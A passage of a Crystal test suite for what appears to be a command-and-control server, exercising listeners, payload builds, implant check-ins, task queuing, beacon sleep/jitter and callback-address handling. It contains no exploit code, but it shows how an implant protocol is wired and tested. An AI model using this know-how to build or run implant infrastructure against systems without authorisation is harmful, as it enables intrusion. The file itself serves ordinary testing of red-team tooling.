    client.delete("/api/v1/listeners/#{listener_id}", headers)

    # Unknown payload ids are 404s everywhere.
    response = client.get("/api/v1/payloads/999999", headers)
    response.status_code.should eq 404
    response = client.get("/api/v1/payloads/999999/download", headers)
    response.status_code.should eq 404
    response = client.delete("/api/v1/payloads/999999", headers)
    response.status_code.should eq 404
  end

  it "serves check-ins on listener sockets with attribution" do
    client = api_client
    headers = auth_headers
    port = Halite::TEST_LISTENER_PORT

    # Reuse the listener the CRUD spec left running (spec-main, 45s ±10%).
    response = client.get("/api/v1/listeners", headers)
    listener = JSON.parse(response.body)["listeners"].as_a.find { |l| l["name"].as_s == "spec-main" }
    listener.should_not be_nil
    listener_id = listener.not_nil!["id"].as_s

    # Generate a payload through the listener, then register the implant on
    # the listener's OWN socket: first check-in carries the payload id (no
    # key yet) and comes back with the minted agent identity.
    response = client.post("/api/v1/listeners/#{listener_id}/payloads", headers, %({}))
    response.status_code.should eq 202
    payload_id = JSON.parse(response.body)["payload"]["id"].as_i64
    wait_for_payload(client, headers, payload_id)

    # (os_info as its own literal: a %(...) nested inside another %(...) is
    # plain text, not an interpolation, and would arrive as malformed JSON.)
    os_info = %({"hostname":"LISTEN-PC","username":"op"})
    response = HTTP::Client.post("http://127.0.0.1:#{port}/api/v1/implant/checkin",
      HTTP::Headers{"Content-Type" => "application/octet-stream"},
      implant_checkin_body(payload_id: payload_id, os_info: JSON.parse(os_info)))
    response.status_code.should eq 200
    registered = parse_implant_reply(response.body)
    agent_id = registered.agent_id.not_nil!
    key = registered.key.not_nil!
    # The listener's beacon config rides the registration response.
    registered.sleep.should eq 45
    registered.jitter.should eq 10

    # Queue a task, then check in as the registered agent on the socket.
    response = client.post("/api/v1/agents/#{agent_id}/tasks", headers,
      %({"type":"sysinfo","args":{}}))
    response.status_code.should eq 201
    task_id = JSON.parse(response.body)["task"]["id"].as_i64

    response = HTTP::Client.post("http://127.0.0.1:#{port}/api/v1/implant/checkin",
      implant_headers(key),
      implant_checkin_body(agent_id: agent_id))
    response.status_code.should eq 200
    info = parse_implant_reply(response.body)
    info.sleep.should eq 45
    info.jitter.should eq 10
    info.tasks.size.should eq 1
    parse_task_record(info.tasks[0]).id.should eq task_id

    # Report the result through the same socket.
    result = JSON.parse(%({"task_id":#{task_id},"status":"done","exit_code":0,"stdout":"NT AUTHORITY\\\\system","stderr":""}))
    response = HTTP::Client.post("http://127.0.0.1:#{port}/api/v1/implant/checkin",
      implant_headers(key),
      implant_checkin_body(agent_id: agent_id, results: [result]))
    response.status_code.should eq 200
    response = client.get("/api/v1/tasks/#{task_id}", headers)
    detail = JSON.parse(response.body)
    detail["task"]["status"].as_s.should eq "done"
    detail["result"]["stdout"].as_s.should contain "system"

    # A different listener rejects the agent (wrong listener) — and also a
    # payload attributed to spec-main (registration gating). The build need
    # not be finished for the attribution check: only the row matters.
    response = client.post("/api/v1/listeners", headers,
      %({"name":"spec-other","host":"127.0.0.1","port":#{Halite::TEST_LISTENER_PORT2}}))
    response.status_code.should eq 201
    other_id = JSON.parse(response.body)["listener"]["id"].as_s
    response = HTTP::Client.post("http://127.0.0.1:#{Halite::TEST_LISTENER_PORT2}/api/v1/implant/checkin",
      implant_headers(key),
      implant_checkin_body(agent_id: agent_id))
    response.status_code.should eq 403
    parse_implant_reply(response.body).error.should eq "wrong listener"
    response = client.post("/api/v1/listeners/#{listener_id}/payloads", headers, %({}))
    response.status_code.should eq 202
    stray_payload_id = JSON.parse(response.body)["payload"]["id"].as_i64
    response = HTTP::Client.post("http://127.0.0.1:#{Halite::TEST_LISTENER_PORT2}/api/v1/implant/checkin",
      HTTP::Headers{"Content-Type" => "application/octet-stream"},
      implant_checkin_body(payload_id: stray_payload_id))
    response.status_code.should eq 403
    parse_implant_reply(response.body).error.should eq "wrong listener"

    # Agents without a listener (e.g. after their listener was deleted)
    # check in anywhere.
    legacy = Halite.provision_agent("legacy-agent")
    legacy.listener_id.should be_nil
    response = HTTP::Client.post("http://127.0.0.1:#{port}/api/v1/implant/checkin",
      implant_headers(legacy.key),
      implant_checkin_body(agent_id: legacy.id))
    response.status_code.should eq 200

    # Disabling the listener is a kill switch: its socket goes down and its
    # agents are cut off — but the main port stays open as a bypass.
    response = client.patch("/api/v1/listeners/#{listener_id}", headers, %({"enabled":false}))
    response.status_code.should eq 200
    raised = false
    begin
      HTTP::Client.post("http://127.0.0.1:#{port}/api/v1/implant/checkin",
        implant_headers(key),
        implant_checkin_body(agent_id: agent_id))
    rescue IO::Error
      raised = true
    end
    raised.should be_true
    response = client.post("/api/v1/listeners/#{listener_id}/payloads", headers, %({}))
    response.status_code.should eq 409
    response = client.post("/api/v1/implant/checkin", implant_headers(key),
      implant_checkin_body(agent_id: agent_id))
    response.status_code.should eq 200

    # Deleting the listener nulls attribution; the agent still works via the
    # main port.
    client.delete("/api/v1/listeners/#{other_id}", headers)
    response = client.delete("/api/v1/listeners/#{listener_id}", headers)
    response.status_code.should eq 200
    response = client.get("/api/v1/agents/#{agent_id}", headers)
    JSON.parse(response.body)["agent"]["listener_id"].raw.should be_nil
    response = client.post("/api/v1/implant/checkin", implant_headers(key),
      implant_checkin_body(agent_id: agent_id))
    response.status_code.should eq 200
  end

  it "applies a completed sleep task's interval to the agent" do
    client = api_client
    headers = auth_headers
    agent = Halite.provision_agent("sleep-agent")

    # Queue a sleep task exactly like the operator client's command bar.
    response = client.post("/api/v1/agents/#{agent.id}/tasks", headers,
      %({"type":"sleep","args":{"seconds":90,"jitter":35}}))
    response.status_code.should eq 201
    task_id = JSON.parse(response.body)["task"]["id"].as_i64

    # The check-in picks the task up; until the result comes back the
    # interval served is still the old one.
    response = HTTP::Client.post("http://127.0.0.1:#{Halite::TEST_PORT}/api/v1/implant/checkin",
      implant_headers(agent.key),
      implant_checkin_body(agent_id: agent.id))
    response.status_code.should eq 200
    info = parse_implant_reply(response.body)
    info.tasks.size.should eq 1
    info.sleep.should eq agent.sleep
    info.jitter.should eq agent.jitter

    # The implant reports it applied the change: the response to THAT
    # check-in already carries the new interval (it must not push the old
    # values back — the implant overwrites its local sleep/jitter from
    # every response), and the agent record is updated too.
    result = JSON.parse(%({"task_id":#{task_id},"status":"done","exit_code":0,"stdout":"beacon interval updated"}))
    response = HTTP::Client.post("http://127.0.0.1:#{Halite::TEST_PORT}/api/v1/implant/checkin",
      implant_headers(agent.key),
      implant_checkin_body(agent_id: agent.id, results: [result]))
    response.status_code.should eq 200
    info = parse_implant_reply(response.body)
    info.sleep.should eq 90
    info.jitter.should eq 35

    response = client.get("/api/v1/agents/#{agent.id}", headers)
    detail = JSON.parse(response.body)["agent"]
    detail["sleep"].as_i.should eq 90
    detail["jitter"].as_i.should eq 35
  end
end

# The bind-address list's contract semantics (docs/protocol.md "Bind
# addresses"), pinned independently of the machine the specs run on: the
# group ordering, the deterministic local-group sort, the scope stripping
# / canonicalization and the hostname pass-through.
describe "Halite::BindAddresses" do
  it "assembles the stable, local and configured groups in order, deduplicated" do
    # The local group arrives in enumeration order (deliberately mixed);
    # the served list must sort it (IPv4 ascending, then IPv6) and drop
    # every value an earlier group already carries.
    local = ["10.0.0.5", "fe80::1", "192.168.1.1", "127.0.0.1", "::1"]
    configured = ["192.168.1.1", "callback.example", "10.0.0.5", "0.0.0.0", "fe80::1%eth0"]
    Halite::BindAddresses.assemble(local, configured).should eq [
      "0.0.0.0", "127.0.0.1", "::", "::1",
      "10.0.0.5", "192.168.1.1", "fe80::1",
      "callback.example",
    ]
  end

  it "normalizes IP literals and preserves hostnames" do
    # Scope suffixes are interface metadata: stripped, never served.
    Halite::BindAddresses.normalize(" fe80::1%eth0 ").should eq "fe80::1"
    Halite::BindAddresses.normalize("fe80::1%2").should eq "fe80::1"
    # Plain literals canonicalize (lowercase hex, RFC 5952 compression).
    Halite::BindAddresses.normalize("FE80::0:0:1").should eq "fe80::1"
    Halite::BindAddresses.normalize("0:0:0:0:0:0:0:1").should eq "::1"
    Halite::BindAddresses.normalize("2001:DB8::0001:1").should eq "2001:db8::1:1"
    Halite::BindAddresses.normalize("127.0.0.1").should eq "127.0.0.1"
    # Hostnames ride through exactly as configured.
    Halite::BindAddresses.normalize("callback.example").should eq "callback.example"
    Halite::BindAddresses.normalize("Callback-Host").should eq "Callback-Host"
    # Empty carries nothing.
    Halite::BindAddresses.normalize("   ").should be_nil
  end
end
